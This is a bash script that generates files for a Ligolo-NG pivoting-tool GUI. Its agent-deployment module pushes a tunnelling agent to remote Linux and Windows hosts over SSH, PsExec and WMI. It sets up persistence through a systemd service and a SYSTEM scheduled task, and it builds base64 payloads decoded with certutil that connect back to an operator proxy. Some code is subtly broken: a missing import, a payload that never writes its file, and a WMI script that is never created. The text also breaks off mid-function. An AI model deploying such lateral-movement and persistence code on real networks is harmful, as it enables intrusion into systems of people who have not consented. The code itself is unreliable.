#!/bin/bash
# Ligolo-NG GUI Improvements Implementation Script
# This script creates all the new and improved files for your project

cat << 'EOF'
================================================================================
LIGOLO-NG GUI IMPROVEMENTS PACKAGE
================================================================================

This package contains all the improvements and new features for your Ligolo-NG GUI.
Follow these steps to apply the changes:

1. Backup your current project:
   cp -r /path/to/your/ligolo-ng-gui /path/to/backup

2. Apply the improvements by running:
   bash apply_improvements.sh

3. Commit and push to GitHub:
   git add .
   git commit -m "Major improvements: Added session management, agent deployment, monitoring, and more"
   git push origin main

================================================================================
EOF

# Create the improvement application script
cat > apply_improvements.sh << 'SCRIPT_EOF'
#!/bin/bash

echo "Applying Ligolo-NG GUI Improvements..."

# Create new directories
mkdir -p core/advanced
mkdir -p gui/components
mkdir -p utils/security
mkdir -p data/templates
mkdir -p plugins

# ============================================
# NEW FILE: core/session_manager.py
cat > core/session_manager.py << 'EOF'
"""Session management and persistence"""

import json
import os
from datetime import datetime
from pathlib import Path
import logging
from cryptography.fernet import Fernet
import base64
import hashlib

logger = logging.getLogger(__name__)

class SessionManager:
    """Manage and persist sessions with encryption"""
    
    def __init__(self, sessions_dir: str = "data/sessions"):
        self.sessions_dir = sessions_dir
        Path(sessions_dir).mkdir(parents=True, exist_ok=True)
        self.current_session = None
        self.encryption_key = None
    
    def initialize_encryption(self, password: str = None):
        """Initialize encryption with password"""
        if password:
            # Derive key from password
            key = hashlib.sha256(password.encode()).digest()
            self.encryption_key = base64.urlsafe_b64encode(key)
        else:
            # Generate random key
            self.encryption_key = Fernet.generate_key()
        
        self.cipher = Fernet(self.encryption_key)
    
    def save_session(self, filepath: str, proxy, agents, tunnel_manager, forward_manager):
        """Save complete session state"""
        try:
            session = {
                'version': '2.0',
                'timestamp': datetime.now().isoformat(),
                'name': os.path.basename(filepath).replace('.session', ''),
                
                'proxy': {
                    'running': proxy.is_running,
                    'port': proxy.listening_port,
                    'tls_enabled': proxy.tls_enabled,
                    'bind_addr': getattr(proxy, 'bind_addr', '0.0.0.0'),
                    'cert_path': getattr(proxy, 'cert_path', ''),
                    'key_path': getattr(proxy, 'key_path', '')
                },
                
                'agents': [
                    {
                        'id': agent,
                        'connected': True,
                        'proxy_addr': getattr(agents[agent], 'proxy_addr', ''),
                        'ignore_cert': getattr(agents[agent], 'ignore_cert', False)
                    }
                    for agent in agents
                ],
                
                'tunnels': tunnel_manager.list_tunnels(),
                'forwards': forward_manager.list_forwards(),
                
                'metadata': {
                    'created_by': os.getenv('USER', 'unknown'),
                    'hostname': os.uname().nodename,
                    'auto_restore': True
                }
            }
            
            # Serialize to JSON
            session_data = json.dumps(session, indent=2)
            
            # Encrypt if key is available
            if self.cipher:
                session_data = self.cipher.encrypt(session_data.encode()).decode()
                session['encrypted'] = True
            
            # Save to file
            with open(filepath, 'w') as f:
                f.write(session_data)
            
            self.current_session = filepath
            logger.info(f"Session saved to {filepath}")
            return True
            
        except Exception as e:
            logger.error(f"Failed to save session: {e}")
            return False
    
    def load_session(self, filepath: str, password: str = None):
        """Load session from file"""
        try:
            with open(filepath, 'r') as f:
                session_data = f.read()
            
            # Check if encrypted
            try:
                # Try to parse as JSON first
                session = json.loads(session_data)
            except json.JSONDecodeError:
                # Might be encrypted
                if password:
                    self.initialize_encryption(password)
                
                if self.cipher:
                    session_data = self.cipher.decrypt(session_data.encode()).decode()
                    session = json.loads(session_data)
                else:
                    raise ValueError("Session is encrypted but no password provided")
            
            self.current_session = filepath
            logger.info(f"Session loaded from {filepath}")
            return session
            
        except Exception as e:
            logger.error(f"Failed to load session: {e}")
            return None
    
    def auto_save(self, *args, **kwargs):
        """Auto-save current session"""
        if self.current_session:
            return self.save_session(self.current_session, *args, **kwargs)
        else:
            # Create auto-save file
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filepath = os.path.join(self.sessions_dir, f"autosave_{timestamp}.session")
            return self.save_session(filepath, *args, **kwargs)
    
    def list_sessions(self):
        """List available sessions"""
        sessions = []
        
        for file in Path(self.sessions_dir).glob("*.session"):
            try:
                # Get file info
                stat = file.stat()
                sessions.append({
                    'name': file.stem,
                    'path': str(file),
                    'size': stat.st_size,
                    'modified': datetime.fromtimestamp(stat.st_mtime).isoformat()
                })
            except Exception as e:
                logger.error(f"Error reading session file {file}: {e}")
        
        return sorted(sessions, key=lambda x: x['modified'], reverse=True)
    
    def delete_session(self, filepath: str):
        """Delete a session file"""
        try:
            os.remove(filepath)
            logger.info(f"Session deleted: {filepath}")
            return True
        except Exception as e:
            logger.error(f"Failed to delete session: {e}")
            return False
EOF

# ============================================
# NEW FILE: core/agent_deployer.py
cat > core/agent_deployer.py << 'EOF'
"""Agent deployment system"""

import os
import subprocess
import paramiko
import logging
from typing import Dict, Optional
import platform
import base64

logger = logging.getLogger(__name__)

class AgentDeployer:
    """Deploy ligolo agent to remote hosts"""
    
    def __init__(self, agent_binary_path: str = "/usr/local/bin/ligolo-agent"):
        self.agent_binary_path = agent_binary_path
        self.deployment_scripts = {}
        self._load_deployment_scripts()
    
    def _load_deployment_scripts(self):
        """Load platform-specific deployment scripts"""
        
        # Linux deployment script
        self.deployment_scripts['linux'] = '''#!/bin/bash
PROXY_ADDR="{proxy_addr}"
AGENT_PATH="/tmp/ligolo-agent"
IGNORE_CERT="{ignore_cert}"

# Download or copy agent
{agent_transfer}

# Make executable
chmod +x $AGENT_PATH

# Create systemd service
cat > /tmp/ligolo-agent.service << EOL
[Unit]
Description=Ligolo-NG Agent
After=network.target

[Service]
Type=simple
ExecStart=$AGENT_PATH -connect $PROXY_ADDR {cert_flag}
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOL

# Install and start service
sudo mv /tmp/ligolo-agent.service /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable ligolo-agent
sudo systemctl start ligolo-agent
'''
        
        # Windows deployment script
        self.deployment_scripts['windows'] = '''@echo off
set PROXY_ADDR={proxy_addr}
set AGENT_PATH=C:\\Windows\\Temp\\ligolo-agent.exe

REM Download or copy agent
{agent_transfer}

REM Create scheduled task for persistence
schtasks /create /tn "LigoloAgent" /tr "%AGENT_PATH% -connect %PROXY_ADDR% {cert_flag}" /sc onstart /ru SYSTEM /rl HIGHEST /f

REM Start agent
start /b %AGENT_PATH% -connect %PROXY_ADDR% {cert_flag}
'''
    
    def deploy_ssh(self, host: str, port: int, username: str, 
                   password: Optional[str] = None, key_file: Optional[str] = None,
                   proxy_addr: str = "", platform_type: str = "linux",
                   ignore_cert: bool = False, auto_start: bool = True) -> bool:
        """Deploy agent via SSH"""
        try:
            # Create SSH client
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            # Connect
            connect_kwargs = {
                'hostname': host,
                'port': port,
                'username': username
            }
            
            if key_file:
                connect_kwargs['key_filename'] = key_file
            else:
                connect_kwargs['password'] = password
            
            ssh.connect(**connect_kwargs)
            logger.info(f"Connected to {host}:{port}")
            
            # Transfer agent binary
            sftp = ssh.open_sftp()
            remote_path = "/tmp/ligolo-agent" if platform_type == "linux" else "C:\\Windows\\Temp\\ligolo-agent.exe"
            sftp.put(self.agent_binary_path, remote_path)
            sftp.chmod(remote_path, 0o755)
            logger.info(f"Agent transferred to {remote_path}")
            
            # Prepare deployment script
            script = self.deployment_scripts[platform_type].format(
                proxy_addr=proxy_addr,
                ignore_cert="-ignore-cert" if ignore_cert else "",
                cert_flag="-ignore-cert" if ignore_cert else "",
                agent_transfer=f"# Agent already transferred to {remote_path}"
            )
            
            # Execute deployment script
            if platform_type == "linux":
                stdin, stdout, stderr = ssh.exec_command(f"bash -c '{script}'")
            else:
                # For Windows, create and execute batch file
                batch_path = "C:\\Windows\\Temp\\deploy_ligolo.bat"
                sftp_file = sftp.file(batch_path, 'w')
                sftp_file.write(script)
                sftp_file.close()
                stdin, stdout, stderr = ssh.exec_command(f"cmd /c {batch_path}")
            
            # Check result
            exit_code = stdout.channel.recv_exit_status()
            
            if exit_code == 0:
                logger.info(f"Agent deployed successfully to {host}")
                return True
            else:
                error = stderr.read().decode()
                logger.error(f"Deployment failed: {error}")
                return False
                
        except Exception as e:
            logger.error(f"SSH deployment failed: {e}")
            return False
        finally:
            try:
                ssh.close()
            except:
                pass
    
    def generate_payload(self, proxy_addr: str, platform_type: str = "linux",
                        ignore_cert: bool = False) -> str:
        """Generate deployment payload/script"""
        
        # Read agent binary
        with open(self.agent_binary_path, 'rb') as f:
            agent_data = f.read()
        
        # Encode agent
        agent_b64 = base64.b64encode(agent_data).decode()
        
        if platform_type == "linux":
            payload = f'''#!/bin/bash
# Ligolo-NG Agent Deployment Payload
AGENT_B64="{agent_b64}"
echo $AGENT_B64 | base64 -d > /tmp/ligolo-agent
chmod +x /tmp/ligolo-agent
nohup /tmp/ligolo-agent -connect {proxy_addr} {"-ignore-cert" if ignore_cert else ""} &
'''
        elif platform_type == "windows":
            payload = f'''@echo off
REM Ligolo-NG Agent Deployment Payload
set AGENT_B64={agent_b64}
certutil -decode -f agent.tmp C:\\Windows\\Temp\\ligolo-agent.exe
del agent.tmp
start /b C:\\Windows\\Temp\\ligolo-agent.exe -connect {proxy_addr} {"-ignore-cert" if ignore_cert else ""}
'''
        else:
            payload = f"# Unsupported platform: {platform_type}"
        
        return payload
    
    def deploy_psexec(self, host: str, username: str, password: str,
                      proxy_addr: str, ignore_cert: bool = False) -> bool:
        """Deploy via PSExec for Windows"""
        try:
            # Check if psexec is available
            psexec_path = self._find_psexec()
            if not psexec_path:
                logger.error("PSExec not found")
                return False
            
            # Copy agent to target
            copy_cmd = [
                psexec_path,
                f"\\\\{host}",
                "-u", username,
                "-p", password,
                "-c",
                self.agent_binary_path
            ]
            
            result = subprocess.run(copy_cmd, capture_output=True, text=True)
            
            if result.returncode != 0:
                logger.error(f"Failed to copy agent: {result.stderr}")
                return False
            
            # Execute agent
            exec_cmd = [
                psexec_path,
                f"\\\\{host}",
                "-u", username,
                "-p", password,
                "-d",  # Don't wait
                "-s",  # Run as SYSTEM
                "C:\\Windows\\ligolo-agent.exe",
                "-connect", proxy_addr
            ]
            
            if ignore_cert:
                exec_cmd.append("-ignore-cert")
            
            result = subprocess.run(exec_cmd, capture_output=True, text=True)
            
            if result.returncode == 0:
                logger.info(f"Agent deployed to {host} via PSExec")
                return True
            else:
                logger.error(f"Failed to execute agent: {result.stderr}")
                return False
                
        except Exception as e:
            logger.error(f"PSExec deployment failed: {e}")
            return False
    
    def _find_psexec(self) -> Optional[str]:
        """Find PSExec binary"""
        possible_paths = [
            "/usr/bin/psexec",
            "/usr/local/bin/psexec",
            "/opt/psexec/psexec",
            "psexec"  # In PATH
        ]
        
        for path in possible_paths:
            if os.path.exists(path) or shutil.which(path):
                return path
        
        return None
    
    def deploy_wmi(self, host: str, username: str, password: str,
                   proxy_addr: str, ignore_cert: bool = False) -> bool:
        """Deploy via WMI for Windows"""
        try:
            import wmi
            
            # Connect to remote host
            conn = wmi.WMI(host, user=username, password=password)
            
            # Copy agent binary (base64 encoded)
            with open(self.agent_binary_path, 'rb') as f:
                agent_data = base64.b64encode(f.read()).decode()
            
            # Create VBS script to decode and execute
            vbs_script = f'''
Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objFile = objFSO.CreateTextFile("C:\\Windows\\Temp\\agent.b64", True)
objFile.WriteLine "{agent_data}"
objFile.Close

Set objShell = CreateObject("WScript.Shell")
objShell.Run "certutil -decode C:\\Windows\\Temp\\agent.b64 C:\\Windows\\Temp\\ligolo-agent.exe", 0, True
objShell.Run "C:\\Windows\\Temp\\ligolo-agent.exe -connect {proxy_addr} {"-ignore-cert" if ignore_cert else ""}", 0, False
'''
            
            # Execute VBS script
            process_id, return_value = conn.Win32_Process.Create(
                CommandLine=f'cscript //B //NoLogo C:\\Windows\\Temp\\deploy.vbs'
            )
            
            if return_value == 0:
                logger.info(f"Agent deployed to {host} via WMI")
                return True
            else:
                logger.error(f"WMI deployment failed with code {return_value}")
                return False
                
        except Exception as e:
            logger.error(f"WMI deployment failed: {e}")
            return False
EOF

# ============================================
# NEW FILE: core/socks_manager.py
cat > core/socks_manager.py << 'EOF'
"""SOCKS proxy management"""

import subprocess
import threading
import socket
import logging
from typing import Dict, List, Optional

logger = logging.getLogger(__name__)

class SocksProxy:
    """Individual SOCKS proxy instance"""
    
    def __init__(self, port: int, agent_id: str):
        self.port = port
        self.agent_id = agent_id
        self.active = False
        self.connections = 0
        self.bytes_transferred = 0
        self.process = None

class SocksManager:
    """Manage SOCKS proxy functionality"""
    
    def __init__(self, ligolo_proxy):
        self.proxy = ligolo_proxy
        self.socks_proxies: Dict[int, SocksProxy] = {}
        self.monitor_thread = None
        self.monitoring = False
    
    def create_socks_listener(self, port: int, agent_id: str) -> bool:
        """Create SOCKS5 proxy through agent"""
        try:
            # Check if port is available
            if not self._is_port_available(port):
                logger.error(f"Port {port} is already in use")
                return False
            
            # Check if agent exists
            if agent_id not in self.proxy.agents:
                logger.error(f"Agent {agent_id} not found")
                return False
            
            # Create SOCKS proxy
            socks = SocksProxy(port, agent_id)
            
            # Send command to ligolo proxy to start SOCKS
            cmd = f"listener_add --addr 0.0.0.0:{port} --to {agent_id} --socks5\n"
            if self.proxy.send_command(cmd):
                socks.active = True
                self.socks_proxies[port] = socks
                logger.info(f"SOCKS5 proxy created on port {port} for agent {agent_id}")
                
                # Start monitoring
                if not self.monitoring:
                    self._start_monitoring()
                
                return True
            else:
                logger.error("Failed to create SOCKS proxy")
                return False
                
        except Exception as e:
            logger.error(f"Failed to create SOCKS proxy: {e}")
            return False
    
    def remove_socks_listener(self, port: int) -> bool:
        """Remove SOCKS proxy"""
        try:
            if port not in self.socks_proxies:
                logger.warning(f"No SOCKS proxy on port {port}")
                return False
            
            # Send command to remove listener
            cmd = f"listener_del --port {port}\n"
            if self.proxy.send_command(cmd):
                del self.socks_proxies[port]
                logger.info(f"SOCKS proxy on port {port} removed")
                return True
            else:
                logger.error("Failed to remove SOCKS proxy")
                return False
                
        except Exception as e:
            logger.error(f"Failed to remove SOCKS proxy: {e}")
            return False
    
    def list_socks_proxies(self) -> List[Dict]:
        """List active SOCKS proxies"""
        return [
            {
                'port': port,
                'agent_id': socks.agent_id,
                'active': socks.active,
                'connections': socks.connections,
                'bytes_transferred': socks.bytes_transferred
            }
            for port, socks in self.socks_proxies.items()
        ]
    
    def _is_port_available(self, port: int) -> bool:
        """Check if port is available"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind(('0.0.0.0', port))
            sock.close()
            return True
        except:
            return False
    
    def _start_monitoring(self):
        """Start monitoring SOCKS proxies"""
        self.monitoring = True
        self.monitor_thread = threading.Thread(target=self._monitor_loop, daemon=True)
        self.monitor_thread.start()
    
    def _monitor_loop(self):
        """Monitor SOCKS proxy connections"""
        import time
        
        while self.monitoring:
            try:
                for port, socks in self.socks_proxies.items():
                    # Get connection count
                    connections = self._count_connections(port)
                    socks.connections = connections
                    
                    # Check if still active
                    if not self._is_port_listening(port):
                        socks.active = False
                
                time.sleep(5)  # Update every 5 seconds
                
            except Exception as e:
                logger.error(f"Monitor error: {e}")
    
    def _count_connections(self, port: int) -> int:
        """Count active connections to port"""
        try:
            result = subprocess.run(
                ['ss', '-tn', f'sport = :{port}'],
                capture_output=True,
                text=True
            )
            
            # Count established connections
            lines = result.stdout.strip().split('\n')
            return len([l for l in lines if 'ESTAB' in l])
            
        except:
            return 0
    
    def _is_port_listening(self, port: int) -> bool:
        """Check if port is listening"""
        try:
            result = subprocess.run(
                ['ss', '-ln', f'sport = :{port}'],
                capture_output=True,
                text=True
            )
            
            return f':{port}' in result.stdout
            
        except:
            return False
    
    def stop_all(self):
        """Stop all SOCKS proxies"""
        self.monitoring = False
        
        for port in list(self.socks_proxies.keys()):
            self.remove_socks_listener(port)
EOF

# ============================================
# NEW FILE: utils/notifications.py
cat > utils/notifications.py << 'EOF'
"""Notification system for alerts"""

import logging
import requests
import json
from typing import List, Dict, Optional
from datetime import datetime
from enum import Enum

logger = logging.getLogger(__name__)

class NotificationLevel(Enum):
    INFO = "info"
    WARNING = "warning"
    ERROR = "error"
    CRITICAL = "critical"

class NotificationHandler:
    """Base notification handler"""
    
    def send(self, title: str, message: str, level: NotificationLevel):
        raise NotImplementedError

class DesktopNotificationHandler(NotificationHandler):
    """Desktop notifications"""
    
    def __init__(self):
        self.available = False
        try:
            from plyer import notification
            self.notification = notification
            self.available = True
        except ImportError:
            logger.warning("Desktop notifications not available (install plyer)")
    
    def send(self, title: str, message: str, level: NotificationLevel):
        if not self.available:
            return
        
        try:
            icon = {
                NotificationLevel.INFO: 'info',
                NotificationLevel.WARNING: 'warning',
                NotificationLevel.ERROR: 'error',
                NotificationLevel.CRITICAL: 'error'
            }.get(level, 'info')
            
            self.notification.notify(
                title=title,
                message=message,
                app_icon=None,
                timeout=10
            )
        except Exception as e:
            logger.error(f"Desktop notification failed: {e}")

class WebhookNotificationHandler(NotificationHandler):
    """Webhook notifications (Slack, Discord, etc)"""
    
    def __init__(self, webhook_url: str, webhook_type: str = "slack"):
        self.webhook_url = webhook_url
        self.webhook_type = webhook_type
    
    def send(self, title: str, message: str, level: NotificationLevel):
        try:
            if self.webhook_type == "slack":
                payload = self._format_slack(title, message, level)
            elif self.webhook_type == "discord":
                payload = self._format_discord(title, message, level)
            else:
                payload = {"text": f"{title}: {message}"}
            
            response = requests.post(
                self.webhook_url,
                json=payload,
                timeout=5
            )
            
            if response.status_code != 200:
                logger.error(f"Webhook notification failed: {response.status_code}")
                
        except Exception as e:
            logger.error(f"Webhook notification failed: {e}")
    
    def _format_slack(self, title: str, message: str, level: NotificationLevel) -> Dict:
        """Format for Slack webhook"""
        color = {
            NotificationLevel.INFO: "#36a64f",
            NotificationLevel.WARNING: "#ff9900",
            NotificationLevel.ERROR: "#ff0000",
            NotificationLevel.CRITICAL: "#990000"
        }.get(level, "#808080")
        
        return {
            "attachments": [{
                "color": color,
                "title": title,
                "text": message,
                "footer": "Ligolo-NG GUI",
                "ts": int(datetime.now().timestamp())
            }]
        }
    
    def _format_discord(self, title: str, message: str, level: NotificationLevel) -> Dict:
        """Format for Discord webhook"""
        color = {
            NotificationLevel.INFO: 3447003,
            NotificationLevel.WARNING: 16776960,
            NotificationLevel.ERROR: 16711680,
            NotificationLevel.CRITICAL: 10027008
        }.get(level, 8421504)
        
        return {
            "embeds": [{
                "title": title,
                "description": message,
                "color": color,
                "footer": {"text": "Ligolo-NG GUI"},
                "timestamp": datetime.now().isoformat()
            }]
        }

class EmailNotificationHandler(NotificationHandler):
    """Email notifications"""
    
    def __init__(self, smtp_server: str, smtp_port: int, 
                 username: str, password: str, to_email: str):
        self.smtp_server = smtp_server
        self.smtp_port = smtp_port
        self.username = username
        self.password = password
        self.to_email = to_email
    
    def send(self, title: str, message: str, level: NotificationLevel):
        try:
            import smtplib
            from email.mime.text import MIMEText
            from email.mime.multipart import MIMEMultipart
            
            msg = MIMEMultipart()
            msg['From'] = self.username
            msg['To'] = self.to_email
            msg['Subject'] = f"[Ligolo-NG {level.value.upper()}] {title}"
            
            body = f"{message}\n\n---\nSent from Ligolo-NG GUI at {datetime.now()}"
            msg.attach(MIMEText(body, 'plain'))
            
            with smtplib.SMTP(self.smtp_server, self.smtp_port) as server:
                server.starttls()
                server.login(self.username, self.password)
                server.send_message(msg)
                
        except Exception as e:
            logger.error(f"Email notification failed: {e}")

class NotificationManager:
    """Manage notifications and alerts"""
    
    def __init__(self):
        self.handlers: List[NotificationHandler] = []
        self.enabled = True
        self.notification_history = []
        self.filters = {
            NotificationLevel.INFO: True,
            NotificationLevel.WARNING: True,
            NotificationLevel.ERROR: True,
            NotificationLevel.CRITICAL: True
        }
    
    def add_handler(self, handler: NotificationHandler):
        """Add notification handler"""
        self.handlers.append(handler)
        logger.info(f"Added notification handler: {handler.__class__.__name__}")
    
    def remove_handler(self, handler: NotificationHandler):
        """Remove notification handler"""
        if handler in self.handlers:
            self.handlers.remove(handler)
    
    def notify(self, title: str, message: str, level: NotificationLevel = NotificationLevel.INFO):
        """Send notification"""
        if not self.enabled or not self.filters.get(level, True):
            return
        
        # Add to history
        self.notification_history.append({
            'timestamp': datetime.now().isoformat(),
            'title': title,
            'message': message,
            'level': level.value
        })
        
        # Limit history size
        if len(self.notification_history) > 1000:
            self.notification_history = self.notification_history[-1000:]
        
        # Send to all handlers
        for handler in self.handlers:
            try:
                handler.send(title, message, level)
            except Exception as e:
                logger.error(f"Handler {handler.__class__.__name__} failed: {e}")
    
    def set_filter(self, level: NotificationLevel, enabled: bool):
        """Enable/disable notifications for specific level"""
        self.filters[level] = enabled
    
    def clear_history(self):
        """Clear notification history"""
        self.notification_history = []
    
    def get_history(self, limit: int = 100) -> List[Dict]:
        """Get notification history"""
        return self.notification_history[-limit:]
EOF

# ============================================
# NEW FILE: core/monitoring.py
cat > core/monitoring.py << 'EOF'
"""Enhanced monitoring and statistics"""

import psutil
import threading
import time
import logging
from collections import deque
from typing import Dict, List, Optional
from datetime import datetime

logger = logging.getLogger(__name__)

class SystemMonitor:
    """System resource monitoring"""
    
    def __init__(self, update_interval: int = 5):
        self.update_interval = update_interval
        self.monitoring = False
        self.monitor_thread = None
        
        # Data storage (keep last 100 samples)
        self.cpu_history = deque(maxlen=100)
        self.memory_history = deque(maxlen=100)
        self.network_history = deque(maxlen=100)
        self.disk_history = deque(maxlen=100)
        
        self.last_network_io = None
        self.last_disk_io = None
        
    def start_monitoring(self):
        """Start monitoring system resources"""
        if self.monitoring:
            return
        
        self.monitoring = True
        self.monitor_thread = threading.Thread(target=self._monitor_loop, daemon=True)
        self.monitor_thread.start()
        logger.info("System monitoring started")
    
    def stop_monitoring(self):
        """Stop monitoring"""
        self.monitoring = False
        if self.monitor_thread:
            self.monitor_thread.join(timeout=5)
        logger.info("System monitoring stopped")
    
    def _monitor_loop(self):
        """Main monitoring loop"""
        while self.monitoring:
            try:
                timestamp = datetime.now()
                
                # CPU usage
                cpu_percent = psutil.cpu_percent(interval=1)
                self.cpu_history.append({
                    'timestamp': timestamp,
                    'value': cpu_percent
                })
                
                # Memory usage
                memory = psutil.virtual_memory()
                self.memory_history.append({
                    'timestamp': timestamp,
                    'percent': memory.percent,
                    'used': memory.used,
                    'available': memory.available
                })
                
                # Network I/O
                net_io = psutil.net_io_counters()
                if self.last_network_io:
                    bytes_sent = net_io.bytes_sent - self.last_network_io.bytes_sent
                    bytes_recv = net_io.bytes_recv - self.last_network_io.bytes_recv
                    
                    self.network_history.append({
                        'timestamp': timestamp,
                        'bytes_sent': bytes_sent,
                        'bytes_recv': bytes_recv,
                        'packets_sent': net_io.packets_sent - self.last_network_io.packets_sent,
                        'packets_recv': net_io.packets_recv - self.last_network_io.packets_recv
                    })
                self.last_network_io = net_io
                
                # Disk I/O
                disk_io = psutil.disk_io_counters()
                if self.last_disk_io:
                    self.disk_history.append({
                        'timestamp': timestamp,
                        'read_bytes': disk_io.read_bytes - self.last_disk_io.read_bytes,
                        'write_bytes': disk_io.write_bytes - self.last_disk_io.write_bytes
                    })
                self.last_disk_io = disk_io
                
                time.sleep(self.update_interval)
                
            except Exception as e:
                logger.error(f"Monitoring error: {e}")
                time.sleep(self.update_interval)
    
    def get_current_stats(self) -> Dict:
        """Get current system statistics"""
        try:
            cpu_info = {
                'percent': psutil.cpu_percent(interval=0.1),
                'count': psutil.cpu_count(),
                'freq': psutil.cpu_freq().current if psutil.cpu_freq() else 0
            }
            
            memory = psutil.virtual_memory()
            memory_info = {
                'total': memory.total,
                'available': memory.available,
                'percent': memory.percent,
                'used': memory.used
            }
            
            disk = psutil.disk_usage('/')
            disk_info = {
                'total': disk.total,
                'used': disk.used,
                'free': disk.free,
                'percent': disk.percent
            }
            
            # Network interfaces
            interfaces = []
            for iface, addrs in psutil.net_if_addrs().items():
                for addr in addrs:
                    if addr.family == 2:  # AF_INET
                        interfaces.append({
                            'name': iface,
                            'ip': addr.address,
                            'netmask': addr.netmask
                        })
            
            return {
                'cpu': cpu_info,
                'memory': memory_info,
                'disk': disk_info,
                'interfaces': interfaces,
                'timestamp': datetime.now().isoformat()
            }
            
        except Exception as e:
            logger.error(f"Failed to get system stats: {e}")
            return {}
    
    def get_process_info(self, pid: int) -> Optional[Dict]:
        """Get information about specific process"""
        try:
            process = psutil.Process(pid)
            
            return {
                'pid': pid,
                'name': process.name(),
                'status': process.status(),
                'cpu_percent': process.cpu_percent(),
                'memory_percent': process.memory_percent(),
                'memory_info': process.memory_info()._asdict(),
                'connections': len(process.connections()),
                'threads': process.num_threads(),
                'create_time': datetime.fromtimestamp(process.create_time()).isoformat()
            }
            
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            return None
        except Exception as e:
            logger.error(f"Failed to get process info: {e}")
            return None

class TunnelMonitor:
    """Monitor tunnel performance and statistics"""
    
    def __init__(self, tunnel_manager):
        self.tunnel_manager = tunnel_manager
        self.tunnel_stats = {}
        self.monitoring = False
        self.monitor_thread = None
    
    def start_monitoring(self):
        """Start monitoring tunnels"""
        if self.monitoring:
            return
        
        self.monitoring = True
        self.monitor_thread = threading.Thread(target=self._monitor_tunnels, daemon=True)
        self.monitor_thread.start()
    
    def stop_monitoring(self):
        """Stop monitoring"""
        self.monitoring = False
        if self.monitor_thread:
            self.monitor_thread.join(timeout=5)
    
    def _monitor_tunnels(self):
        """Monitor tunnel statistics"""
        while self.monitoring:
            try:
                for tunnel in self.tunnel_manager.list_tunnels():
                    name = tunnel['name']
                    stats = self.tunnel_manager.get_tunnel_stats(name)
                    
                    if stats:
                        if name not in self.tunnel_stats:
                            self.tunnel_stats[name] = {
                                'history': deque(maxlen=100),
                                'total_sent': 0,
                                'total_received': 0
                            }
                        
                        # Calculate rates
                        prev = self.tunnel_stats[name].get('last_stats', stats)
                        sent_rate = (stats['bytes_sent'] - prev['bytes_sent']) / 5  # per second
                        recv_rate = (stats['bytes_received'] - prev['bytes_received']) / 5
                        
                        self.tunnel_stats[name]['history'].append({
                            'timestamp': datetime.now(),
                            'sent_rate': sent_rate,
                            'recv_rate': recv_rate,
                            'packets_sent': stats['packets_sent'],
                            'packets_received': stats['packets_received']
                        })
                        
                        self.tunnel_stats[name]['last_stats'] = stats
                        self.tunnel_stats[name]['total_sent'] = stats['bytes_sent']
                        self.tunnel_stats[name]['total_received'] = stats['bytes_received']
                
                time.sleep(5)
                
            except Exception as e:
                logger.error(f"Tunnel monitoring error: {e}")
                time.sleep(5)
    
    def get_tunnel_stats(self, tunnel_name: str) -> Optional[Dict]:
        """Get statistics for specific tunnel"""
        return self.tunnel_stats.get(tunnel_name)
    
    def get_all_stats(self) -> Dict:
        """Get all tunnel statistics"""
        return self.tunnel_stats
EOF

# ============================================
# NEW FILE: gui/components/bandwidth_graph.py
cat > gui/components/bandwidth_graph.py << 'EOF'
"""Bandwidth graph component"""

import tkinter as tk
from tkinter import ttk
import matplotlib
matplotlib.use('TkAgg')
from matplotlib.figure import Figure
from matplotlib.backends.backend_tkagg import FigureCanvasTkAgg
from matplotlib.animation import FuncAnimation
from collections import deque
from datetime import datetime
import numpy as np

class BandwidthGraph:
    """Real-time bandwidth visualization"""
    
    def __init__(self, parent, title="Bandwidth Usage"):
        self.parent = parent
        self.title = title
        
        # Data storage
        self.time_data = deque(maxlen=60)  # Last 60 samples
        self.upload_data = deque(maxlen=60)
        self.download_data = deque(maxlen=60)
        
        # Initialize with zeros
        for _ in range(60):
            self.time_data.append(0)
            self.upload_data.append(0)
            self.download_data.append(0)
        
        self._setup_ui()
        self.animation = None
    
    def _setup_ui(self):
        """Setup graph UI"""
        # Create frame
        self.frame = ttk.LabelFrame(self.parent, text=self.title, padding="5")
        self.frame.pack(fill=tk.BOTH, expand=True)
        
        # Create matplotlib figure
        self.figure = Figure(figsize=(8, 4), dpi=80, facecolor='#f0f0f0')
        self.ax = self.figure.add_subplot(111)
        
        # Style the plot
        self.ax.set_xlabel('Time (seconds ago)')
        self.ax.set_ylabel('Speed (KB/s)')
        self.ax.grid(True, alpha=0.3)
        self.ax.set_facecolor('#ffffff')
        
        # Create lines
        self.upload_line, = self.ax.plot([], [], 'r-', label='Upload', linewidth=2)
        self.download_line, = self.ax.plot([], [], 'b-', label='Download', linewidth=2)
        self.ax.legend(loc='upper right')
        
        # Set initial limits
        self.ax.set_xlim(60, 0)
        self.ax.set_ylim(0, 100)
        
        # Create canvas
        self.canvas = FigureCanvasTkAgg(self.figure, self.frame)
        self.canvas.draw()
        self.canvas.get_tk_widget().pack(fill=tk.BOTH, expand=True)
        
        # Stats frame
        stats_frame = ttk.Frame(self.frame)
        stats_frame.pack(fill=tk.X, pady=5)
        
        self.upload_label = ttk.Label(stats_frame, text="Upload: 0 KB/s", foreground='red')
        self.upload_label.pack(side=tk.LEFT, padx=10)
        
        self.download_label = ttk.Label(stats_frame, text="Download: 0 KB/s", foreground='blue')
        self.download_label.pack(side=tk.LEFT, padx=10)
        
        self.total_label = ttk.Label(stats_frame, text="Total: 0 MB")
        self.total_label.pack(side=tk.LEFT, padx=10)
    
    def update_data(self, upload_speed: float, download_speed: float):
        """Update graph data"""
        # Convert to KB/s
        upload_kb = upload_speed / 1024
        download_kb = download_speed / 1024
        
        # Add new data
        self.upload_data.append(upload_kb)
        self.download_data.append(download_kb)
        
        # Update lines
        x_data = list(range(60, 0, -1))
        self.upload_line.set_data(x_data, list(self.upload_data))
        self.download_line.set_data(x_data, list(self.download_data))
        
        # Auto-scale Y axis
        max_val = max(max(self.upload_data), max(self.download_data))
        if max_val > 0:
            self.ax.set_ylim(0, max_val * 1.1)
        
        # Update labels
